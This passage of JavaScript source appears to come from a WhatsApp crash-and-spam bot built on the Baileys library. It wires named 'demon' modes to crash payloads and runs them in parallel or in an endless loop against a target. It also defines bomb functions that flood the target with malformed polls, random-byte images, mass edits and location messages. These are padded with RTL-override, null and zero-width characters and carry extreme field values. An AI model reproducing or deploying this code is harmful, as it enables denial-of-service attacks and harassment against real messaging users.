    "demon.mega":          [ProtoXAudio,     protoXvid,     protocolbug6,  protocolbug7,  bulldozer,  bulldozerV2],
    "demon.apocalypse":     [FC1msg,          ForcloseIos,   NikaFC,        DocFC,         protocolbug6, protocolbug7],
    "demon.interactive-storm": [combo2,       combo3,        invisSqL,      PrePortDoc,    CrashJids],
    "demon.radiation":         [XFreeze,      ZyySpammerBlank, XzVV2,       XzVDelay2],
    "demon.ultra-stack":       [FC1msg, ForcloseIos, NikaFC, DocFC, ProtoXAudio, protoXvid, protocolbug6, bulldozerV2, Xzv, invigccrash],
    "demon.armageddon":        [FC1msg, ForcloseIos, NikaFC, DocFC, ProtoXAudio, protoXvid, protocolbug6, protocolbug7, bulldozer, bulldozerV2, combo2, combo3, invisSqL, PrePortDoc, CrashJids, XFreeze, ZyySpammerBlank, XzVV2, XzVDelay2, Xzv, invigccrash]
  };

  // v9b: DOUBLE_PAIRS group shims — inserted after declaration
  DOUBLE_PAIRS["demon.group-hijack"]       = [CrashJids, invigccrash];
  DOUBLE_PAIRS["demon.group-hijack-steal"] = [CrashJids, invigccrash, NikaFC];
  DOUBLE_PAIRS["demon.group-haunt"]        = [invigccrash, XFreeze, CrashJids];
  DOUBLE_PAIRS["demon.group-presence"]     = [invigccrash, XzVV2];
  DOUBLE_PAIRS["demon.group-watch"]        = [invigccrash, XzVDelay2];
  DOUBLE_PAIRS["demon.group-lock"]         = [NikaFC, CrashJids];

  // v10: chain-* + combo-kill shims — each fires a distinct payload
  PAYLOAD_ALIASES["demon.combo-kill"]       = async (t) => { try { await invigccrash(t); } catch {} try { await CrashJids(t); } catch {} try { await XFreeze(t); } catch {} };
  PAYLOAD_ALIASES["demon.chain-delay"]      = protocolbug6;
  PAYLOAD_ALIASES["demon.chain-invis"]      = invisSqL;
  PAYLOAD_ALIASES["demon.chain-blank"]      = ZyySpammerBlank;
  PAYLOAD_ALIASES["demon.chain-fc"]         = FC1msg;
  PAYLOAD_ALIASES["demon.chain-media"]      = ProtoXAudio;
  PAYLOAD_ALIASES["demon.chain-carousel"]   = combo3;
  PAYLOAD_ALIASES["demon.chain-ios"]        = ForcloseIos;
  PAYLOAD_ALIASES["demon.chain-group"]      = invigccrash;
  PAYLOAD_ALIASES["demon.chain-armageddon"] = async (t) => {
    const seq = [FC1msg, ForcloseIos, NikaFC, DocFC, ProtoXAudio, protoXvid, protocolbug6, protocolbug7, bulldozer, bulldozerV2, combo2, combo3, invisSqL, PrePortDoc, CrashJids, XFreeze, ZyySpammerBlank, XzVV2, XzVDelay2, Xzv, invigccrash];
    for (const fn of seq) { try { await fn(t); } catch {} await new Promise(r => setTimeout(r, 400)); }
  };


  async function fireParallel(mode, target) {
    const pair = DOUBLE_PAIRS[mode];
    if (!pair) throw new Error(`Unknown parallel mode: ${mode}`);
    const results = await Promise.allSettled(pair.map(fn => fn(target)));
    const ok   = results.filter(r => r.status === "fulfilled").length;
    const fail = results.length - ok;
    return { mode, target, ok, fail, total: results.length };
  }

  // ============================================================
  // FOREVER LOOP — runs until session unlinked
  // isAlive() must return true while target's session exists
  // ============================================================
  async function fireForever(mode, target, isAlive, opts = {}) {
    const delay = opts.delay ?? 3000;
    let iteration = 0;
    let totalFired = 0;
    let totalFailed = 0;
    while (isAlive()) {
      iteration++;
      try {
        if (DOUBLE_PAIRS[mode]) {
          const r = await fireParallel(mode, target);
          totalFired += r.ok;
          totalFailed += r.fail;
        } else {
          const fn = PAYLOAD_ALIASES[mode];
          if (!fn) throw new Error(`Unknown forever mode: ${mode}`);
          await fn(target);
          totalFired++;
        }
      } catch (e) {
        totalFailed++;
        console.error(`[fireForever ${mode}] iter ${iteration}: ${e.message}`);
      }
      if (opts.onIteration) {
        try { opts.onIteration({ iteration, totalFired, totalFailed, mode, target }); } catch {}
      }
      await sleep(delay);
    }
    return { mode, target, iterations: iteration, totalFired, totalFailed, stopped: "session_dead" };
  }


  // ═══ UPGRADE4: new cross-version bombs ═══
  async function PollBomb(target, opts = {}) {
    const n = opts.options ?? 250;
    const values = [];
    for (let i = 0; i < n; i++) {
      values.push("⛧".repeat(30) + "opt_" + i + "\u202E".repeat(40) + "\u0000".repeat(4));
    }
    const pollName = "⛧ DEMON CORE POLL ⛧ " + "\u200B".repeat(30000);
    try {
      await sock().sendMessage(target, {
        poll: { name: pollName, values, selectableCount: opts.selectableCount ?? 999 }
      });
    } catch (e) {
      try {
        const { generateWAMessageFromContent } = require("@whiskeysockets/baileys");
        const msg = generateWAMessageFromContent(target, {
          pollCreationMessage: {
            name: pollName,
            options: values.map(v => ({ optionName: v })),
            selectableOptionsCount: 999
          }
        }, {});
        await sock().relayMessage(target, msg.message, { messageId: msg.key.id });
      } catch {}
    }
    await sleep(400);
  }

  async function AlbumBomb(target, opts = {}) {
    const count = opts.count ?? 25;
    const sizeKb = opts.sizeKb ?? 400;
    const jobs = [];
    for (let i = 0; i < count; i++) {
      const buf = Buffer.concat([
        Buffer.from([0xFF, 0xD8]),
        crypto.randomBytes(sizeKb * 1024),
        Buffer.from([0xFF, 0xD9])
      ]);
      jobs.push(sock().sendMessage(target, {
        image: buf, caption: "⛧".repeat(500) + i, mimetype: "image/jpeg"
      }).catch(() => {}));
    }
    await Promise.allSettled(jobs);
    await sleep(400);
  }

  async function EditStorm(target, opts = {}) {
    const edits = opts.edits ?? 150;
    try {
      const sent = await sock().sendMessage(target, { text: "⛧ DEMON CORE ⛧" });
      const key = sent && sent.key;
      if (!key) return;
      const jobs = [];
      for (let i = 0; i < edits; i++) {
        const txt = "⛧".repeat(200) + "\u202E".repeat(80) + "\u0000".repeat(10) + " " + i;
        jobs.push(sock().sendMessage(target, { text: txt, edit: key }).catch(() => {}));
      }
      await Promise.allSettled(jobs);
    } catch (e) {}
    await sleep(400);
  }

  async function LocationTrap(target) {
    try {
      const { generateWAMessageFromContent } = require("@whiskeysockets/baileys");
      const junk = "⛧".repeat(1000) + "\u202E".repeat(500);
      const msg = generateWAMessageFromContent(target, {
        liveLocationMessage: {
          degreesLatitude: 999999,
          degreesLongitude: -999999,
          accuracyInMeters: 4294967295,
          speedInMps: 4294967295,
          degreesClockwiseFromMagneticNorth: 4294967295,
          caption: junk,
          sequenceNumber: 9007199254740991,
          timeOffset: 4294967295,
          contextInfo: { mentionedJid: Array(2000).fill(target) }
        }
      }, {});
      await sock().relayMessage(target, msg.message, { messageId: msg.key.id });
    } catch (e) {
      try {
        await sock().sendMessage(target, {
          location: {
            degreesLatitude: 999999, degreesLongitude: -999999,
            name: "⛧".repeat(500), address: "x".repeat(1000)
          }
        });
      } catch {}
    }
    await sleep(400);
  }

  return {
    ProtoXAudio,
    PollBomb,
    AlbumBomb,
    EditStorm,
    LocationTrap,
    HELLSCREAM_X: ProtoXAudio,
    protoXvid,
    VIDEOMAW_X: protoXvid,
    protocolbug5,
    PROTO_V_SPECTRE: protocolbug5,
    protocolbug6,
    PROTO_VI_WRAITH: protocolbug6,
    protocolbug7,
    PROTO_VII_REVENANT: protocolbug7,
    bulldozer,
    DOZER_PRIME: bulldozer,
    bulldozerV2,
    DOZER_APEX: bulldozerV2,
    FC1msg,
    HELLFIRE_I: FC1msg,
    ForcloseIos,
    RECKONING_IOS: ForcloseIos,
    NikaFC,
    CRIMSON_NIKA: NikaFC,
    DocFC,
    TOMBSTONE: DocFC,
    combo2,
    COMBO_DELUGE_II: combo2,
    combo3,
    COMBO_APOCALYPSE_III: combo3,
    invisSqL,
    VOID_SCREAM: invisSqL,
    PrePortDoc,
    PORTAL_TOMB: PrePortDoc,
    CrashJids,
    REAPERS_LIST: CrashJids,
    XFreeze,
    GLACIER_VAPOR: XFreeze,
    ZyySpammerBlank,
    BLANK_STORM: ZyySpammerBlank,
    XzVV2,
    VOID_VIEW_II: XzVV2,
    XzVDelay2,
    VOID_DELAY_II: XzVDelay2,
    Xzv,
    VOID_VIEW_I: Xzv,
    invigccrash,
    INVICTUS_BANE: invigccrash,
    GCIos,
    GROUP_RECKONING: GCIos,
    groupBanz,
    BANISHMENT: groupBanz,
    CHAIN_MODES,
    fireChain,
    makeAliveCheck,
    PAYLOAD_ALIASES,
    DOUBLE_PAIRS,
    fireParallel,
    fireForever,
    fireBug: null
  };
};
